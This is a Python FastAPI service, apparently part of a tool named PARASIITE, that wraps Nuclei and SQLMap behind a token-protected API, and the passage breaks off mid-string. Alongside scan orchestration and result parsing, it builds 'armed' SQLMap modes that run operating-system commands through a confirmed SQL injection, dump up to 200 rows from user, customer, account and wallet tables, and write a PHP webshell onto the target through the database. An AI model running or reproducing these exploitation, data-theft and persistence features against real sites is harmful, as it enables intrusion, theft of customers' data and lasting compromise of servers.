#!/usr/bin/env python3
"""
Internal scanner-tools API for PARASIITE.
Exposes Nuclei + SQLMap over HTTP on the Docker network only.
"""

from __future__ import annotations

import hmac
import ipaddress
import json
import os
import re
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
from pathlib import Path
from typing import Any, Callable
from urllib.parse import urlparse

from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import JSONResponse
from pydantic import BaseModel, Field

app = FastAPI(title="PARASIITE Scanner Tools", docs_url=None, redoc_url=None)


@app.middleware("http")
async def require_service_auth(request: Request, call_next: Callable[..., Any]) -> Any:
    # Network placement is not authorization: other edge-network workloads must
    # not gain SQLMap command/dump or listener-control privileges.
    if request.url.path == "/health":
        return await call_next(request)
    expected = os.environ.get("SCANNER_TOOLS_TOKEN", "")
    supplied = request.headers.get("authorization", "")
    if not expected or not hmac.compare_digest(supplied, f"Bearer {expected}"):
        return JSONResponse(status_code=503 if not expected else 403, content={"detail": "Scanner service authentication failed."})
    return await call_next(request)


NUCLEI_BIN = os.environ.get("NUCLEI_BIN", "nuclei")
SQLMAP_BIN = os.environ.get("SQLMAP_BIN", "sqlmap")
NUCLEI_TIMEOUT = int(os.environ.get("NUCLEI_TIMEOUT_SEC", "240"))
SQLMAP_TIMEOUT = int(os.environ.get("SQLMAP_TIMEOUT_SEC", "360"))
MAX_CONCURRENCY = int(os.environ.get("SCANNER_MAX_CONCURRENCY", "2"))
_sem = threading.Semaphore(MAX_CONCURRENCY)

# Desktop UA for the challenge pre-flight. Many bot walls reject obvious
# scanner agents outright, so this must look like a browser to give a truthful
# answer about whether the *site* is reachable or the *edge* is challenging.
RANDOM_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

# ---------------------------------------------------------------------------
# Async job registry.
#
# Nuclei/SQLMap runs routinely take 5–7 minutes. A single synchronous HTTP
# request that long trips Node's built-in fetch (undici) 300s headersTimeout on
# the caller side and surfaces as an opaque "fetch failed". Instead the caller
# POSTs to /nuclei/start (returns instantly with a job id) and polls /job/{id}.
# Every HTTP call is sub-second, so no client timeout ever fires regardless of
# how long the underlying tool takes — the tool's own subprocess timeout governs.
# ---------------------------------------------------------------------------
JOB_TTL_SEC = 1800  # forget completed jobs after 30 min
_jobs: dict[str, dict[str, Any]] = {}
_jobs_lock = threading.Lock()


def _reap_jobs() -> None:
    now = time.time()
    with _jobs_lock:
        stale = [k for k, v in _jobs.items() if now - v.get("updated", now) > JOB_TTL_SEC]
        for k in stale:
            _jobs.pop(k, None)


def _set_job(job_id: str, **fields: Any) -> None:
    with _jobs_lock:
        job = _jobs.setdefault(job_id, {})
        job.update(fields)
        job["updated"] = time.time()


def _set_active_job(job_id: str, **fields: Any) -> None:
    """Complete a job without overwriting a concurrent cancellation."""
    with _jobs_lock:
        job = _jobs.setdefault(job_id, {})
        if job.get("status") == "cancelled":
            return
        job.update(fields)
        job["updated"] = time.time()


def _run_job(job_id: str, worker: Callable[[str], dict[str, Any]]) -> None:
    # Bound total concurrency across all jobs; wait up to 3 min for a slot so a
    # queued job isn't dropped just because another scan is mid-flight.
    if not _sem.acquire(timeout=180):
        _set_active_job(job_id, status="error", detail="Scanner busy — no slot within 180s.")
        return
    try:
        with _jobs_lock:
            job = _jobs.setdefault(job_id, {})
            if job.get("status") == "cancelled":
                return
            job["status"] = "running"
            job["updated"] = time.time()
        result = worker(job_id)
        _set_active_job(job_id, status="done", result=result)
    except subprocess.TimeoutExpired:
        _set_active_job(job_id, status="error", detail="Tool timed out.")
    except HTTPException as e:
        _set_active_job(job_id, status="error", detail=str(e.detail))
    except Exception as e:  # noqa: BLE001 - report any worker failure to caller
        _set_active_job(job_id, status="error", detail=str(e)[:500])
    finally:
        _sem.release()


def _start_job(tool: str, worker: Callable[[str], dict[str, Any]]) -> dict[str, Any]:
    _reap_jobs()
    job_id = uuid.uuid4().hex
    _set_job(job_id, status="queued", tool=tool)
    threading.Thread(target=_run_job, args=(job_id, worker), daemon=True).start()
    return {"ok": True, "job_id": job_id, "status": "queued", "tool": tool}

PRIVATE_HOST_RE = re.compile(
    r"^(localhost|.*\.localhost|.*\.local|.*\.internal|.*\.lan)$", re.I
)


def _is_private_host(hostname: str) -> bool:
    host = hostname.lower().strip("[]")
    # Exact lab aliases are explicit authorization, not a network-wide private allowance.
    lab_hosts = {
        item.strip().lower()
        for item in os.environ.get("PARASIITE_LAB_HOSTS", "").split(",")
        if item.strip()
    }
    if host in lab_hosts:
        return False
    if PRIVATE_HOST_RE.match(host):
        return True
    try:
        ip = ipaddress.ip_address(host)
        return bool(
            ip.is_private
            or ip.is_loopback
            or ip.is_link_local
            or ip.is_reserved
            or ip.is_multicast
        )
    except ValueError:
        pass
    try:
        infos = socket.getaddrinfo(host, None)
        for info in infos:
            addr = info[4][0]
            ip = ipaddress.ip_address(addr)
            if (
                ip.is_private
                or ip.is_loopback
                or ip.is_link_local
                or ip.is_reserved
                or ip.is_multicast
            ):
                return True
    except OSError:
        raise HTTPException(status_code=400, detail="Host did not resolve.")
    return False


def assert_public_url(url: str) -> str:
    try:
        parsed = urlparse(url)
    except Exception as e:
        raise HTTPException(status_code=400, detail=f"Invalid URL: {e}") from e
    if parsed.scheme not in ("http", "https"):
        raise HTTPException(status_code=400, detail="Only http/https allowed.")
    if not parsed.hostname:
        raise HTTPException(status_code=400, detail="URL missing hostname.")
    if _is_private_host(parsed.hostname):
        raise HTTPException(status_code=400, detail="Refusing private/internal target.")
    return url


def _sanitize_proxy(proxy: str | None) -> str | None:
    if not proxy:
        return None
    p = proxy.strip()
    if not re.match(r"^(https?|socks[45]?)://", p, re.I):
        p = "http://" + p
    if not re.match(r"^(https?|socks[45]?)://[^\s]+$", p, re.I):
        raise HTTPException(status_code=400, detail="Invalid proxy URL.")
    return p


def _sanitize_headers(headers: list[str] | None) -> list[str]:
    out: list[str] = []
    for h in headers or []:
        line = str(h).replace("\r", "").replace("\n", "").strip()
        if ":" in line and len(line) <= 1024:
            out.append(line)
        if len(out) >= 20:
            break
    return out


class NucleiRequest(BaseModel):
    url: str
    severity: str = Field(default="medium,high,critical")
    tags: str = Field(default="cve,misconfig,exposure,vuln,xss,sqli,rce,lfi,ssrf")
    rate_limit: int | None = Field(default=80, ge=5, le=200)
    headers: list[str] | None = None
    proxy: str | None = None


class SqlmapRequest(BaseModel):
    url: str
    method: str = Field(default="GET")
    data: str | None = None
    level: int = Field(default=3, ge=1, le=5)
    risk: int = Field(default=2, ge=1, le=3)
    param: str | None = None
    headers: list[str] | None = None
    proxy: str | None = None
    delay: int | None = Field(default=None, ge=0, le=10)
    os_cmd: str | None = Field(default=None, max_length=500)
    # Armed data-theft mode: dump user/customer tables (capped).
    dump: bool = Field(default=False)
    # Bounded sample is valid only for an explicitly approved database/table.
    sample_database: str | None = Field(default=None, max_length=64)
    sample_table: str | None = Field(default=None, max_length=64)
    # Armed persistence: write a webshell file via the DBMS (--file-write/--file-dest).
    file_write: str | None = Field(default=None, max_length=10_000)
    file_dest: str | None = Field(default=None, max_length=500)
    # Read-only SQL through the confirmed injection (--sql-query). Used for
    # bounded schema enumeration and row dumps.
    sql_query: str | None = Field(default=None, max_length=5_000)


class ListenerRequest(BaseModel):
    port: int = Field(ge=1024, le=65535)
    seconds: int = Field(default=600, ge=5, le=3600)
    # Stop any existing session on the port and bind a clean one. Callers that
    # verify a fresh marker need an unshared transcript.
    force: bool = Field(default=False)


@app.get("/health")
def health() -> dict[str, Any]:
    # Cheap presence check only. Running `nuclei -version` / `sqlmap --version`
    # here (subprocess, cold Python startup) could exceed the caller's health
    # timeout and cause both tools to be silently skipped for the whole scan.
    nuclei_ok = shutil.which(NUCLEI_BIN) is not None
    sqlmap_ok = shutil.which(SQLMAP_BIN) is not None
    return {"ok": nuclei_ok or sqlmap_ok, "nuclei": nuclei_ok, "sqlmap": sqlmap_ok}


def _parse_nuclei_stats(stderr: str) -> dict[str, Any]:
    """Pull the last `-stats-json` line (emitted to stderr) so the app can tell a
    genuinely-clean 'no findings' run from one where most requests failed and the
    result is therefore untrustworthy. Values in the stats JSON are strings."""
    requests = errors = templates = percent = None
    for line in stderr.splitlines():
        line = line.strip()
        if '"requests"' not in line or '"errors"' not in line:
            continue
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            continue
        try:
            requests = int(row.get("requests"))
            errors = int(row.get("errors"))
        except (TypeError, ValueError):
            continue
        try:
            templates = int(row.get("templates"))
        except (TypeError, ValueError):
            pass
        try:
            percent = int(float(row.get("percent")))
        except (TypeError, ValueError):
            pass
    return {"requests": requests, "errors": errors, "templates": templates, "percent": percent}


def _do_nuclei(req: NucleiRequest) -> dict[str, Any]:
    """Blocking Nuclei run. Assumes URL already validated and a concurrency slot
    already held by the caller (sync endpoint or job runner)."""
    url = assert_public_url(req.url.strip())
    started = time.time()
    findings: list[dict[str, Any]] = []
    raw_lines: list[str] = []
    try:
        with tempfile.NamedTemporaryFile(
            mode="w+", suffix=".jsonl", delete=False
        ) as tmp:
            out_path = tmp.name
        rate_limit = req.rate_limit if req.rate_limit else 80
        concurrency = "10" if rate_limit <= 25 else "25"
        cmd = [
            NUCLEI_BIN,
            "-u",
            url,
            "-jsonl",
            "-o",
            out_path,
            "-silent",
            "-severity",
            req.severity,
            "-rl",
            str(rate_limit),
            "-c",
            concurrency,
            "-timeout",
            "10",
            "-retries",
            "1",
            "-ni",
            # Periodic run stats (to stderr) let us report whether the run was
            # healthy or degraded, so "0 findings" isn't mistaken for "clean".
            "-stats",
            "-stats-json",
            "-stats-interval",
            "5",
        ]
        if req.tags:
            cmd.extend(["-tags", req.tags])
        for h in _sanitize_headers(req.headers):
            cmd.extend(["-H", h])
        proxy = _sanitize_proxy(req.proxy)
        if proxy:
            cmd.extend(["-proxy", proxy])
        proc = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=NUCLEI_TIMEOUT,
        )
        try:
            with open(out_path, "r", encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = line.strip()
                    if not line:
                        continue
                    raw_lines.append(line[:2000])
                    try:
                        row = json.loads(line)
                    except json.JSONDecodeError:
                        continue
                    info = row.get("info") or {}
                    sev = str(info.get("severity") or "info").upper()
                    if sev not in {"CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"}:
                        sev = "INFO"
                    name = str(info.get("name") or row.get("template-id") or "Nuclei finding")
                    template_id = str(row.get("template-id") or "")
                    matched = str(row.get("matched-at") or row.get("host") or url)
                    desc = str(info.get("description") or name)[:2000]
                    findings.append(
                        {
                            "title": name[:200],
                            "severity": sev,
                            "category": "Nuclei",
                            "description": desc,
                            "evidence": f"Template: {template_id}\nMatched: {matched}\nURL: {url}"[
                                :4000
                            ],
                            "remediation": "Review and patch the affected component; verify against the Nuclei template references.",
                            "references": list(
                                (info.get("reference") or [])[:10]
                                if isinstance(info.get("reference"), list)
                                else ([str(info.get("reference"))] if info.get("reference") else [])
                            )[:10],
                            "templateId": template_id,
                        }
                    )
        finally:
            try:
                os.unlink(out_path)
            except OSError:
                pass
        stats = _parse_nuclei_stats(proc.stderr or "")
        requests = stats["requests"]
        errors = stats["errors"]
        error_rate = (errors / requests) if (requests and requests > 0) else None
        # Degraded = nuclei crashed, sent nothing, or a large share of requests
        # failed (target down / throttling us) — so absence of findings is not
        # trustworthy. Small error counts on big runs are normal, so require a
        # meaningful sample before flagging.
        degraded = bool(
            proc.returncode != 0
            or (requests is not None and requests == 0)
            or (error_rate is not None and requests and requests > 50 and error_rate > 0.2)
        )
        return {
            "ok": True,
            "tool": "nuclei",
            "url": url,
            "elapsedMs": int((time.time() - started) * 1000),
            "exitCode": proc.returncode,
            "findings": findings[:80],
            "stderr": (proc.stderr or "")[-2000:],
            "rawCount": len(raw_lines),
            "requests": requests,
            "errors": errors,
            "errorRate": round(error_rate, 4) if error_rate is not None else None,
            "templatesLoaded": stats["templates"],
            "percentComplete": stats["percent"],
            "degraded": degraded,
        }
    except subprocess.TimeoutExpired:
        raise HTTPException(status_code=504, detail="Nuclei timed out.") from None
    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e)[:500]) from e


def _probe_is_challenge(url: str, headers: list[str] | None) -> tuple[bool, str]:
    """Cheap pre-flight: is the target answering with a bot challenge page?

    SQLMap cannot test anything behind an interactive challenge — it spends its
    entire budget on "content is heavily dynamic" retries against the
    interstitial and then times out (observed on Cloudflare-fronted targets:
    600s+ for zero coverage). One quick GET lets us skip that waste and report
    the real reason coverage is missing.
    """
    try:
        req = urllib.request.Request(
            url, headers={"User-Agent": RANDOM_UA}
        )
        for h in headers or []:
            if ":" in h:
                k, v = h.split(":", 1)
                req.add_header(k.strip(), v.strip())
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read(20000).decode("utf-8", "replace")
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
    except urllib.error.HTTPError as e:
        body = e.read(20000).decode("utf-8", "replace") if e.fp else ""
        hdrs = {k.lower(): v for k, v in e.headers.items()} if e.headers else {}
    except Exception:
        return (False, "")
    hit = _looks_like_challenge(body, hdrs)
    return (hit, _challenge_vendor(body, hdrs))


_CHALLENGE_BODY = (
    "just a moment",
    "checking your browser",
    "cf-browser-verification",
    "cdn-cgi/challenge-platform",
    "enable javascript and cookies to continue",
    "verify you are human",
    "ddos protection by",
    "attention required!",
    "_pxhd",
    "datadome",
)


def _looks_like_challenge(body: str, hdrs: dict[str, str]) -> bool:
    if hdrs.get("cf-mitigated", "").lower() == "challenge":
        return True
    low = body.lower()
    return any(marker in low for marker in _CHALLENGE_BODY)


def _challenge_vendor(body: str, hdrs: dict[str, str]) -> str:
    low = body.lower()
    if "cf-ray" in hdrs or "cf-mitigated" in hdrs or "cloudflare" in low or "cdn-cgi" in low:
        return "Cloudflare"
    if "x-datadome" in hdrs or "datadome" in low:
        return "DataDome"
    if "x-px" in hdrs or "perimeterx" in low:
        return "PerimeterX"
    return "an edge bot-protection service"


# SQLMap tells us within seconds when a WAF is answering instead of the app.
# Waiting out the full timeout in that case wastes the whole scan budget and
# then reports a generic timeout, hiding the real cause (coverage is zero).
_SQLMAP_WAF_RE = re.compile(
    r"waf/ips identified as '([^']+)'|responded with an http error code \(403\)",
    re.I,
)


def _sqlmap_unescape(value: str) -> str:
    """Decode SQLMap's escapes in inline values (`\\u001f`, `\\/`, `\\'`)."""
    out: list[str] = []
    i = 0
    while i < len(value):
        if value[i] == "\\" and i + 1 < len(value):
            nxt = value[i + 1]
            if nxt == "u" and i + 6 <= len(value):
                try:
                    out.append(chr(int(value[i + 2 : i + 6], 16)))
                    i += 6
                    continue
                except ValueError:
                    pass
            if nxt == "x" and i + 4 <= len(value):
                try:
                    out.append(chr(int(value[i + 2 : i + 4], 16)))
                    i += 4
                    continue
                except ValueError:
                    pass
            if nxt == "/":
                out.append("/")
                i += 2
                continue
            if nxt == "'":
                out.append("'")
                i += 2
                continue
            if nxt == "\\":
                out.append("\\")
                i += 2
                continue
        out.append(value[i])
        i += 1
    return "".join(out)


def _parse_sqlmap_query_rows(out: str) -> list[list[str]]:
    """Extract rows from SQLMap's --sql-query output.

    SQLMap prints results after a `SELECT ... [N]:` line either as `[*] value`
    lines (multiple rows) or inline after the colon as `... : 'value'` (one
    row). Inline values are double-escaped (`\\\\u001f`), so the unescape runs
    twice. Only the result block is read so unrelated log tables are ignored.
    """
    lines = out.splitlines()
    for index, line in enumerate(lines):
        if not line.strip().endswith("]:"):
            continue
        rows: list[list[str]] = []
        cursor = index + 1
        while cursor < len(lines):
            s = lines[cursor].strip()
            if s.startswith("[*] "):
                rows.append([_sqlmap_unescape(_sqlmap_unescape(s[4:].strip()))])
            elif s.startswith("|") and s.endswith("|"):
                rows.append([_sqlmap_unescape(_sqlmap_unescape(cell.strip())) for cell in s[1:-1].split("|")])
            elif s.startswith("+") and set(s) <= set("+-"):
                pass
            elif not s:
                pass
            else:
                break
            cursor += 1
        if rows:
            return rows
    for line in lines:
        stripped = line.strip()
        # Greedy to the final quote; the value may itself contain `:` (URLs).
        match = re.search(r":\s*'(.*)'\s*$", stripped)
        if match and stripped[:6].upper() == "SELECT":
            return [[_sqlmap_unescape(_sqlmap_unescape(match.group(1)))]]
    return []


def _parse_sqlmap_os_cmd_output(out: str) -> str | None:
    """Extract only SQLMap's command-output record, never payload/log echoes.

    Dump.string() emits either `command standard output: 'value'` or a
    delimiter-wrapped multiline value after evalCmd() returned target output.
    In particular, `[INFO] executing ...` and `[INFO] retrieved ...` are not
    sufficient evidence: those can merely reflect the requested command.
    """
    lines = out.splitlines()
    outputs: list[str] = []
    i = 0
    while i < len(lines):
        line = lines[i].strip()
        if not line.lower().startswith("command standard output:"):
            i += 1
            continue
        inline = line.split(":", 1)[1].strip()
        if inline:
            if len(inline) >= 3 and inline.startswith("'") and inline.endswith("'"):
                value = inline[1:-1]
                if value:
                    outputs.append(value)
            i += 1
            continue
        if i + 1 >= len(lines) or lines[i + 1].strip() != "---":
            i += 1
            continue
        end = i + 2
        while end < len(lines) and lines[end].strip() != "---":
            end += 1
        if end < len(lines):
            value = "\n".join(lines[i + 2 : end])
            if value.strip():
                outputs.append(value)
            i = end + 1
        else:
            # A cancelled/killed run can end mid-record; partial output is not
            # treated as a complete, deterministic command-output proof.
            i = end
    return "\n".join(outputs)[-8000:] if outputs else None


def _is_sqlmap_table_border(line: str) -> bool:
    return re.fullmatch(r"\+(?:-+\+)+", line.strip()) is not None


def _is_sqlmap_table_row(line: str) -> bool:
    line = line.strip()
    return line.startswith("|") and line.endswith("|") and line.count("|") >= 2


def _parse_sqlmap_dump_rows(out: str) -> str | None:
    """Return concrete rows only from completed SQLMap data-table blocks.

    Database/table context, a positive entry count, headers, borders, at least
    one data row, and a closing border are all required. Other SQLMap ASCII
    tables (table lists, column metadata, counts) and arbitrary log lines do
    not qualify as extracted data.
    """
    lines = out.splitlines()
    blocks: list[str] = []
    i = 0
    while i + 5 < len(lines):
        database = lines[i].strip()
        table = lines[i + 1].strip()
        count = lines[i + 2].strip()
        if not database.startswith("Database: ") or not database[10:].strip():
            i += 1
            continue
        if not table.startswith("Table: ") or not table[7:].strip():
            i += 1
            continue
        if re.fullmatch(r"\[[1-9]\d* (?:entry|entries)\]", count) is None:
            i += 1
            continue
        if not _is_sqlmap_table_border(lines[i + 3]):
            i += 1
            continue
        if not _is_sqlmap_table_row(lines[i + 4]) or not _is_sqlmap_table_border(lines[i + 5]):
            i += 1
            continue
        end = i + 6
        rows: list[str] = []
        while end < len(lines) and _is_sqlmap_table_row(lines[end]):
            rows.append(lines[end].strip())
            end += 1
        if rows and end < len(lines) and _is_sqlmap_table_border(lines[end]):
            blocks.append("\n".join([database, table, *rows]))
            i = end + 1
        else:
            i += 1
    return "\n".join(blocks)[-8000:] if blocks else None


def _track_sqlmap_process(job_id: str | None, proc: subprocess.Popen[str]) -> bool:
    """Register a live process, or report that cancellation won the race."""
    if job_id is None:
        return True
    with _jobs_lock:
        job = _jobs.get(job_id)
        if not job or job.get("status") == "cancelled":
            return False
        job["process"] = proc
        job["updated"] = time.time()
        return True


def _untrack_sqlmap_process(job_id: str | None, proc: subprocess.Popen[str]) -> None:
    if job_id is None:
        return
    with _jobs_lock:
        job = _jobs.get(job_id)
        if job and job.get("process") is proc:
            job.pop("process", None)
            job["updated"] = time.time()


def _terminate_sqlmap_process(proc: subprocess.Popen[str]) -> None:
    """Kill only this run's private process group (or Windows process tree)."""
    if proc.poll() is not None:
        return
    try:
        if os.name == "posix":
            os.killpg(proc.pid, signal.SIGKILL)
        elif os.name == "nt":
            subprocess.run(
                ["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=5,
                check=False,
            )
        else:
            proc.kill()
    except (OSError, subprocess.SubprocessError):
        try:
            proc.kill()
        except OSError:
            pass
    if proc.poll() is None:
        try:
            proc.kill()
        except OSError:
            pass
    try:
        proc.wait(timeout=5)
    except (OSError, subprocess.TimeoutExpired):
        pass


def _run_sqlmap_streaming(cmd: list[str], job_id: str | None = None) -> tuple[str, str | None]:
    """Run SQLMap, watching output for a WAF/bot wall.

    Returns the captured output and, if the run was abandoned because the edge
    was blocking us, the vendor name. Only abort once BOTH a WAF/403 signal and
    the "heavily dynamic" content complaint have appeared — a bare 403 on one
    probe can still be a legitimate app response worth testing through.
    """
    # Launch through `python -u` so the child's writes are unbuffered and the
    # watcher below sees each line as it happens rather than after exit.
    if cmd and cmd[0] == SQLMAP_BIN:
        resolved = shutil.which(SQLMAP_BIN) or SQLMAP_BIN
        cmd = [sys.executable, "-u", resolved, *cmd[1:]]

    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            env={**os.environ, "PYTHONUNBUFFERED": "1"},
            start_new_session=(os.name == "posix"),
            creationflags=(
                getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0) if os.name == "nt" else 0
            ),
        )
    except FileNotFoundError:
        raise HTTPException(status_code=500, detail="SQLMap binary not found.") from None

    if not _track_sqlmap_process(job_id, proc):
        _terminate_sqlmap_process(proc)
        return "", None

    deadline = time.time() + SQLMAP_TIMEOUT
    chunks: list[str] = []
    vendor: str | None = None
    saw_block_signal = False
    saw_dynamic = False

    assert proc.stdout is not None
    try:
        for line in proc.stdout:
            chunks.append(line)
            low = line.lower()
            m = _SQLMAP_WAF_RE.search(line)
            if m:
                saw_block_signal = True
                if m.group(1):
                    vendor = m.group(1).strip()
            if "heavily dynamic" in low:
                saw_dynamic = True
            if saw_block_signal and saw_dynamic:
                _terminate_sqlmap_process(proc)
                vendor = vendor or "an edge WAF/bot-protection service"
                chunks.append(
                    f"\n[scanner] Aborted early: {vendor} blocked the target; "
                    "parameter testing behind the block cannot succeed.\n"
                )
                break
            if time.time() > deadline:
                _terminate_sqlmap_process(proc)
                raise subprocess.TimeoutExpired(cmd, SQLMAP_TIMEOUT)
        proc.wait(timeout=30)
    except subprocess.TimeoutExpired:
        _terminate_sqlmap_process(proc)
        raise
    finally:
        if proc.poll() is None:
            _terminate_sqlmap_process(proc)
        _untrack_sqlmap_process(job_id, proc)

    return "".join(chunks), vendor


def _do_sqlmap(req: SqlmapRequest, job_id: str | None = None) -> dict[str, Any]:
    """Blocking SQLMap run. Assumes a concurrency slot is already held."""
    url = assert_public_url(req.url.strip())
    if bool(req.sample_database) != bool(req.sample_table):
        raise HTTPException(status_code=400, detail="Sample database and table must be supplied together.")
    if req.sample_database and (not req.dump or not re.fullmatch(r"[A-Za-z0-9_]{1,64}", req.sample_database) or not re.fullmatch(r"[A-Za-z0-9_]{1,64}", req.sample_table or "")):
        raise HTTPException(status_code=400, detail="Invalid or out-of-scope sample selection.")
    method = (req.method or "GET").upper()
    if method not in {"GET", "POST"}:
        raise HTTPException(status_code=400, detail="Only GET/POST supported.")
    started = time.time()

    # Armed os-cmd runs must actually try the injection, so only the
    # non-destructive detection path short-circuits on a challenge wall.
    if not req.os_cmd:
        wall, vendor = _probe_is_challenge(url, req.headers)
        if wall:
            return {
                "ok": True,
                "tool": "sqlmap",
                "url": url,
                "elapsedMs": int((time.time() - started) * 1000),
                "exitCode": 0,
                "findings": [],
                "injectable": False,
                "dbms": None,
                "challengeWall": vendor,
                "logTail": (
                    f"Skipped: {vendor} bot challenge answered the pre-flight request. "
                    "SQLMap cannot test parameters behind an interactive challenge."
                ),
                "osCmd": req.os_cmd,
                "osCmdOutput": None,
                "dumped": False,
                "dumpTail": None,
            }

    findings: list[dict[str, Any]] = []
    try:
        with tempfile.TemporaryDirectory() as tmp:
            cmd = [
                SQLMAP_BIN,
                "-u",
                url,
                "--batch",
                "--crawl=0",
                f"--level={min(req.level, 5)}",
                f"--risk={min(req.risk, 3)}",
                "--threads=4",
                "--timeout=30",
                "--retries=2",
                # A fixed desktop UA rather than --random-agent: bot walls commonly
                # block the scanner-ish agents sqlmap randomises to, which turned
                # every request into a challenge page and made the run useless.
                f"--user-agent={RANDOM_UA}",
                "--output-dir",
                tmp,
                "--flush-session",
                # Detection only: never auto-exploit / enumerate / crack (non-destructive + faster)
                "--answers=follow=N,quit=N,crack=N,exploit=N,dump=N,os-shell=N",
            ]
            if method == "POST" and req.data:
                cmd.extend(["--data", req.data, "--method", "POST"])
            if req.param:
                cmd.extend(["-p", req.param])
            for h in _sanitize_headers(req.headers):
                cmd.extend(["--header", h])
            proxy = _sanitize_proxy(req.proxy)
            if proxy:
                cmd.extend(["--proxy", proxy])
            if req.delay:
                cmd.append(f"--delay={min(req.delay, 10)}")
            # Detection-only runs keep the safe answers. Armed mode (os_cmd set)
            # instead escalates to OS command execution via the DBMS.
            if req.os_cmd:
                safe = [
                    "--answers=follow=N,quit=N,crack=N,dump=N,os-shell=N",
                ]
                for flag in safe:
                    if flag in cmd:
                        cmd.remove(flag)
                cmd.extend(
                    [
                        "--technique=BEU",
                        f"--os-cmd={req.os_cmd}",
                    ]
                )
            # Read-only SQL through the injection (schema enumeration + dumps).
            if req.sql_query:
                safe = [
                    "--answers=follow=N,quit=N,crack=N,dump=N,os-shell=N",
                ]
                for flag in safe:
                    if flag in cmd:
                        cmd.remove(flag)
                cmd.extend(
                    [
                        "--technique=BEU",
                        f"--sql-query={req.sql_query}",
                        "--answers=quit=N,crack=N,dump=N,os-shell=N,follow=N",
                    ]
                )
            # Armed data-theft mode: dump user/customer-like tables, capped.
            # Keeps --dump non-interactive and bounded so a hunt can't pull
            # an entire database.
            if req.dump:
                safe = [
                    "--answers=follow=N,quit=N,crack=N,dump=N,os-shell=N",
                ]
                for flag in safe:
                    if flag in cmd:
                        cmd.remove(flag)
                dump_flags = ["--technique=BEU", "--dump"]
                if req.sample_database and req.sample_table:
                    # Never turn an approved one-row sample into schema-wide dumping.
                    dump_flags.extend(["-D", req.sample_database, "-T", req.sample_table, "--stop=1"])
                else:
                    dump_flags.extend([
                        "-T", "user,users,client,clients,customer,customers,account,accounts,member,members,player,players,wallet,wallets",
                        "--start=1", "--stop=200",
                    ])
                dump_flags.append("--answers=quit=N,crack=N,os-shell=N,follow=N,dump=Y")
                cmd.extend(dump_flags)
            # Armed persistence mode: write a file (webshell) via the DBMS.
            if req.file_write and req.file_dest:
                safe = [
                    "--answers=follow=N,quit=N,crack=N,dump=N,os-shell=N",
                ]
                for flag in safe:
                    if flag in cmd:
                        cmd.remove(flag)
                # Materialize the local file for --file-write.
                tmpshell = Path(tmp) / "shell.php"
                tmpshell.write_text(req.file_write, encoding="utf-8")
                cmd.extend(
                    [
                        "--technique=U",
                        f"--file-write={tmpshell}",
                        f"--file-dest={req.file_dest}",
                        "--answers=quit=N,crack=N,os-shell=N,follow=Y,dump=N",
                    ]
                )
            # Stay non-interactive; never request OS shell / file write modules

            out, wall_vendor = _run_sqlmap_streaming(cmd, job_id)
            low_all = out.lower()
            os_cmd_output = _parse_sqlmap_os_cmd_output(out) if req.os_cmd else None
            dump_rows = _parse_sqlmap_dump_rows(out) if req.dump else None

            # Confirmation detection must be STRICT. SQLMap prints a definitive
            # block ("sqlmap identified the following injection point(s)" +
            # "Parameter: ... Payload: ...") and "parameter 'x' is vulnerable"
            # ONLY when it has confirmed and *retained* an injection point after
            # false-positive elimination.
            #
            # Previously a loose regex (`parameter '...' is`) also matched the
            # routine line "checking if ... parameter 'x' is a false positive",
            # flipping injectable=True on a NON-finding. That produced fake
            # CRITICAL SQLi findings. We now require the definitive markers and
            # explicitly exclude the false-positive / negative phrasings.
            positive = (
                "sqlmap identified the following injection point" in low_all
                or "the following injection point(s)" in low_all
                or re.search(r"parameter '[^']+' is vulnerable", low_all) is not None
            )
            # A definitive confirmation block is authoritative. SQLMap prints the
            # soft heuristic "... might not be injectable" DURING detection, and it
            # co-occurs with genuine confirmations on blind / numeric injections
            # (e.g. MSSQL error-based behind a generic 500 page). Gating on that
            # phrase discarded real, retained injection points — a false negative.
            # The strict positive markers above only appear after SQLMap confirms
            # and *retains* an injection point past false-positive elimination.
            injectable = positive

            dbms = None
            for line in out.splitlines():
                m = re.search(r"back-end DBMS:\s*(.+)", line, re.I)
                if m:
                    dbms = m.group(1).strip()[:120]

            # Capture the concrete injection-point block (Parameter/Type/Title/
            # Payload) so a genuine finding carries real, reproducible proof.
            proof = ""
            if injectable:
                lines = out.splitlines()
                start = next(
                    (i for i, ln in enumerate(lines) if ln.strip().lower().startswith("parameter:")),
                    None,
                )
                if start is not None:
                    block = [ln.rstrip() for ln in lines[start : start + 20]]
                    proof = "\n".join(ln for ln in block if ln.strip())[:2500]

            if injectable:
                # Build a minimal, copy-pasteable reproduction command (drops
                # internal flags like --output-dir/--flush-session) so a bounty
                # report carries a ready-to-run proof, not just prose.
                repro_parts = [SQLMAP_BIN, "-u", f'"{url}"', "--batch",
                               f"--level={min(req.level, 5)}", f"--risk={min(req.risk, 3)}"]
                if method == "POST" and req.data:
                    repro_parts.extend(["--data", f'"{req.data}"', "--method", "POST"])
                if req.param:
                    repro_parts.extend(["-p", req.param])
                repro_cmd = " ".join(repro_parts)
                findings.append(
                    {
                        "title": f"SQL injection confirmed by SQLMap{f' ({dbms})' if dbms else ''}",
                        "severity": "CRITICAL",
                        "category": "SQL Injection",
                        "description": (
                            "SQLMap confirmed and retained an injection point after "
                            "false-positive elimination. The concrete payload block and a "
                            "ready-to-run reproduction command are included in the evidence. "
                            "Reproduce, then remediate with parameterized queries."
                        ),
                        "evidence": (
                            f"URL: {url}\nMethod: {method}\nDBMS: {dbms or 'unknown'}\n\n"
